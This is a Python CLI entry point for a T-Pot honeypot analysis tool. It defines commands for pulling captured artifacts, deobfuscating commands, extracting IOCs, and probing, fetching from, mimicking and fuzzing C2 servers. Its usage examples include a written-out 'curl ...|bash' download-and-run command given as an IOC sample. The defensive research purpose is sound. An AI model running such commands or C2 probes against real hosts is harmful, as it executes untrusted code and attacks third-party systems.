#!/usr/bin/env python3
"""T-Pot CLI — list, pull, export, and forensically analyze honeypot data."""

from __future__ import annotations

import argparse
import getpass
import os
import sys

from . import __version__
from .config import DATA_PATHS, TPotConfig
from . import ui
from . import (
    files_cmd,
    commands_cmd,
    sessions_cmd,
    alerts_cmd,
    stats_cmd,
    search_cmd,
    config_cmd,
    export_cmd,
    forensic_cmd,
    analyze_cmd,
    c2_cmd,
    malware_cmd,
    live_cmd,
)


def _common(p: argparse.ArgumentParser) -> None:
    p.add_argument("--url", help="T-Pot HTTPS URL (TPOT_URL)")
    p.add_argument("--user", help="Basic auth user (TPOT_USER)")
    p.add_argument("--password", help="Basic auth password (TPOT_PASSWORD)")
    p.add_argument("--index", default=None, help="Elasticsearch index pattern")
    p.add_argument("--lookback", default="30d", help="Time window e.g. 24h, 7d, 30d")
    p.add_argument("--external", action="store_true", help="Exclude RFC1918/loopback source IPs")
    p.add_argument("--json", action="store_true", help="JSON output")
    p.add_argument("--verify-tls", action="store_true", help="Verify TLS certificate")


def _apply_common(args, config: TPotConfig) -> TPotConfig:
    if args.url:
        config.url = args.url
    if args.user:
        config.user = args.user
    if getattr(args, "password", None):
        config.password = args.password
    if args.index:
        config.index = args.index
    if args.verify_tls:
        config.verify_tls = True
    if args.external:
        config.exclude_private_ips = True
    return config


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="tpot",
        description="T-Pot honeypot CLI — list, pull, export, and analyze attacks & malware",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  tpot export --external --lookback 7d
  tpot commands --interesting --external
  tpot files list --ssh
  tpot files pull --pick
  tpot analyze export.json
  tpot forensic sample.bin
  tpot analyst 'nohup bash -c ...'
  tpot c2 hunt 8.218.26.127
  tpot c2 fetch 8.218.26.127 --platform linux
  tpot malware analyze sample.bin --deep
  tpot malware iocs 'curl http://1.2.3.4/x.sh|bash'
  tpot live watch --pull --analyze --interval 10
        """,
    )
    parser.add_argument("--version", action="version", version=f"tpot {__version__}")
    sub = parser.add_subparsers(dest="command", required=True)

    p = sub.add_parser("stats", help="Dashboard overview")
    _common(p)
    p.set_defaults(func=stats_cmd.cmd_stats)

    p = sub.add_parser("ips", help="Top attacker IPs or countries")
    _common(p)
    p.add_argument("--limit", type=int, default=20)
    p.add_argument("--by-country", action="store_true")
    p.set_defaults(func=stats_cmd.cmd_ips)

    p = sub.add_parser("commands", help="List Cowrie commands")
    _common(p)
    p.add_argument("--limit", type=int, default=100)
    p.add_argument("--interesting", action="store_true", help="Only flagged commands")
    p.add_argument("--top", type=int, default=0, help="Also show top N command counts")
    p.set_defaults(func=commands_cmd.cmd_commands)

    p = sub.add_parser("sessions", help="SSH login attempts")
    _common(p)
    p.add_argument("--limit", type=int, default=50)
    p.add_argument("--success", action="store_true", help="Successful logins only")
    p.set_defaults(func=sessions_cmd.cmd_sessions)

    p = sub.add_parser("alerts", help="Suricata alerts")
    _common(p)
    p.add_argument("--limit", type=int, default=40)
    p.add_argument("--top", type=int, default=0, help="Aggregate top signatures")
    p.add_argument("--cve", action="store_true", help="Only CVE-related signatures")
    p.set_defaults(func=alerts_cmd.cmd_alerts)

    p = sub.add_parser("search", help="Elasticsearch query_string search")
    _common(p)
    p.add_argument("query", help="ES query string")
    p.add_argument("--limit", type=int, default=30)
    p.set_defaults(func=search_cmd.cmd_search)

    # export — files + commands combined
    p = sub.add_parser("export", help="Export files + commands snapshot to JSON")
    _common(p)
    p.add_argument("--output", "-o", help="Output directory")
    p.add_argument("--limit", type=int, default=2000)
    p.add_argument("--interesting", action="store_true", help="Only interesting commands")
    p.add_argument("--ssh", action="store_true", help="Include SSH filesystem scan in files")
    p.add_argument("--analyze", action="store_true", help="Run forensic pipeline on export")
    p.set_defaults(func=export_cmd.cmd_export)

    # analyze orchestrator
    p = sub.add_parser("analyze", help="Run full forensic pipeline on file/IP/command/batch JSON")
    p.add_argument("target", help="Path, IP, command string, or export JSON")
    p.add_argument("--output", "-o", help="Analysis output directory")
    p.set_defaults(func=analyze_cmd.cmd_analyze)

    # forensic tools
    p = sub.add_parser("forensic", help="Static malware forensics on file or command")
    p.add_argument("target", help="File path or command string")
    p.set_defaults(func=forensic_cmd.cmd_forensic)

    p = sub.add_parser("analyst", help="Universal analyst (command or binary)")
    p.add_argument("target", help="File path or command string")
    p.set_defaults(func=forensic_cmd.cmd_analyst)

    p = sub.add_parser("deobfuscate", help="Deobfuscate shell command")
    p.add_argument("command", help="Obfuscated shell command")
    p.set_defaults(func=forensic_cmd.cmd_deobfuscate)

    p = sub.add_parser("payload", help="Deep payload/IOC analysis on binary")
    p.add_argument("file", help="Binary path")
    p.set_defaults(func=forensic_cmd.cmd_payload)

    p = sub.add_parser("endpoints", help="Extract URL paths from binary")
    p.add_argument("file", help="Binary path")
    p.set_defaults(func=forensic_cmd.cmd_endpoints)

    # c2 subcommands
    pc2 = sub.add_parser("c2", help="C2 hunt, fetch, attack, fuzz")
    pc2_sub = pc2.add_subparsers(dest="c2_cmd", required=True)

    ph = pc2_sub.add_parser("hunt", help="Probe C2 HTTP/TCP endpoints and ports")
    ph.add_argument("host")
    ph.add_argument("--port", type=int, default=60127)
    ph.set_defaults(func=c2_cmd.cmd_c2_hunt)

    pf = pc2_sub.add_parser("fetch", help="Download payloads from P2Pinfect-style C2")
    pf.add_argument("host")
    pf.add_argument("--port", type=int, default=60127)
    pf.add_argument("--platform", choices=["linux", "windows"], help="Default: both")
    pf.set_defaults(func=c2_cmd.cmd_c2_fetch)

    pa = pc2_sub.add_parser("attack", help="C2 mimicry and audit probes")
    pa.add_argument("host")
    pa.add_argument("--port", type=int, default=60127)
    pa.add_argument("--profile", help="Bot profile JSON from analyst")
    pa.set_defaults(func=c2_cmd.cmd_c2_attack)

    pz = pc2_sub.add_parser("fuzz", help="Raw TCP protocol fuzzing")
    pz.add_argument("host")
    pz.add_argument("--port", type=int, default=60127)
    pz.set_defaults(func=c2_cmd.cmd_c2_fuzz)

    # malware analysis toolkit
    pm = sub.add_parser("malware", help="Deobfuscation, stages, IOCs, and full analysis")
    pm_sub = pm.add_subparsers(dest="malware_cmd", required=True)

    pma = pm_sub.add_parser("analyze", help="Full pipeline: deobfuscate, stages, IOCs, probe, fetch")
    pma.add_argument("target", help="File path or shell command")
    pma.add_argument("--deep", action="store_true", help="Run payload_analyst deep scan on binaries")
    pma.add_argument("--no-fetch", action="store_true", help="Skip downloading URLs from commands")
    pma.add_argument("--no-probe", action="store_true", help="Skip live HTTP/C2 probes")
    pma.add_argument("--output", "-o", help="Report output directory")
    pma.add_argument("--json", action="store_true")
    pma.set_defaults(func=malware_cmd.cmd_malware_analyze)

    pmd = pm_sub.add_parser("deobfuscate", help="Deobfuscate obfuscated shell command")
    pmd.add_argument("target", help="Command string or file containing command")
    pmd.add_argument("--json", action="store_true")
    pmd.set_defaults(func=malware_cmd.cmd_malware_deobfuscate)

    pms = pm_sub.add_parser("stages", help="Extract multi-stage dropper chain")
    pms.add_argument("target", help="File path or shell command")
    pms.add_argument("--json", action="store_true")
    pms.set_defaults(func=malware_cmd.cmd_malware_stages)

    pmi = pm_sub.add_parser("iocs", help="Extract IPs, URLs, domains, paths, endpoints")
    pmi.add_argument("target", help="File path or shell command")
    pmi.add_argument("--output", "-o", help="Write IOC JSON to file")
    pmi.add_argument("--json", action="store_true")
    pmi.set_defaults(func=malware_cmd.cmd_malware_iocs)

    pmp = pm_sub.add_parser("pull", help="Pull recent artifacts and analyze")
    _common(pmp)
    pmp.add_argument("--output", "-o", help="Sample output directory")
    pmp.add_argument("--analyze", action="store_true", help="Run orchestrator on pulled samples")
    pmp.add_argument("--interesting", action="store_true", default=True, help="Analyze interesting commands if pull fails")
    pmp.add_argument("--limit", type=int, default=20)
    pmp.set_defaults(func=malware_cmd.cmd_malware_pull)

    # live monitoring
    pl = sub.add_parser("live", help="Live stats, pull, and malware analysis")
    pl_sub = pl.add_subparsers(dest="live_cmd", required=True)

    plw = pl_sub.add_parser("watch", help="Live dashboard with polling")
    _common(plw)
    plw.add_argument("--interval", type=int, default=10, help="Poll interval seconds")
    plw.add_argument("--pull", action="store_true", help="Auto-pull new file artifacts via SSH")
    plw.add_argument("--analyze", action="store_true", help="Auto-analyze new files/commands")
    plw.add_argument("--output", "-o", help="Output directory for pulls and reports")
    plw.add_argument("--limit", type=int, default=30)
    plw.add_argument("--no-clear", action="store_true", help="Do not clear screen between updates")
    plw.add_argument("--no-poll-files", action="store_true", help="Skip file artifact polling (commands/stats only)")
    plw.set_defaults(func=live_cmd.cmd_live_watch)

    pls = pl_sub.add_parser("stats", help="One-shot activity snapshot")
    _common(pls)
    pls.set_defaults(func=live_cmd.cmd_live_stats)

    # files
    pf = sub.add_parser("files", help="List and pull captured artifacts")
    pf_sub = pf.add_subparsers(dest="files_cmd", required=True)

    pl = pf_sub.add_parser("list", help="List known artifacts (ES + optional SSH)")
    _common(pl)
    pl.add_argument("--ssh", action="store_true", help="Also scan T-Pot host /data/* via SSH")
    pl.add_argument("--source", choices=["es", "ssh", "all"], default="es")
    pl.add_argument("--category", default="all", help="cowrie_dl,dionaea,... or all")
    pl.set_defaults(func=files_cmd.cmd_files_list)

    pb = pf_sub.add_parser("browse", help="Browse a remote data directory via SSH")
    pb.add_argument("--path", help="Remote path (default: /data/cowrie/dl)")
    pb.add_argument("--category", default="cowrie_dl", choices=list(DATA_PATHS.keys()))
    pb.add_argument("--limit", type=int, default=100)
    pb.set_defaults(func=files_cmd.cmd_files_browse)

    pp = pf_sub.add_parser("pull", help="Download artifacts via SSH/SFTP")
    pp.add_argument("hashes", nargs="*", help="SHA256 hash or filename")
    pp.add_argument("--pick", action="store_true", help="Interactive selection")
    pp.add_argument("--all", action="store_true", help="Pull all from SSH scan")
    pp.add_argument("--output", "-o", help="Output directory")
    pp.add_argument("--lookback", default="30d")
    pp.add_argument("--external", action="store_true")
    pp.add_argument("--limit", type=int, default=200)
    pp.set_defaults(func=files_cmd.cmd_files_pull)

    # config
    pc = sub.add_parser("config", help="Show or initialize configuration")
    pc_sub = pc.add_subparsers(dest="action", required=True)
    pc_sub.add_parser("show", help="Show current config").set_defaults(func=config_cmd.cmd_config)
    pc_sub.add_parser("init", help="Interactive setup").set_defaults(func=config_cmd.cmd_config)
    ps = pc_sub.add_parser("set", help="Set individual values")
    ps.add_argument("--url")
    ps.add_argument("--user")
    ps.add_argument("--password")
    ps.add_argument("--ssh-host")
    ps.add_argument("--ssh-user")
    ps.add_argument("--ssh-password")
    ps.add_argument("--output-dir")
    ps.set_defaults(func=config_cmd.cmd_config)

    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    config = TPotConfig.load()
    if hasattr(args, "lookback"):
        pass  # common
    if hasattr(args, "url"):
        config = _apply_common(args, config)
    if getattr(args, "output", None) and args.command in ("export", "analyze"):
        config.output_dir = args.output

    local_cmds = ("config", "c2", "forensic", "analyst", "deobfuscate", "payload", "endpoints", "analyze")
    needs_auth = args.command not in local_cmds
    if args.command == "malware" and getattr(args, "malware_cmd", None) != "pull":
        needs_auth = False
    if needs_auth and config.user and not config.password:
        if getattr(args, "action", None) != "init":
            try:
                config.password = getpass.getpass("T-Pot password: ")
            except (EOFError, KeyboardInterrupt):
                ui.error("Password required")
                return 2

    try:
        return args.func(args, config)
    except KeyboardInterrupt:
        ui.console.print("\n[warn]Interrupted[/warn]")
        return 130
    except Exception as exc:
        ui.error(str(exc))
        if os.environ.get("TPOT_DEBUG"):
            raise
        return 1


if __name__ == "__main__":
    sys.exit(main())
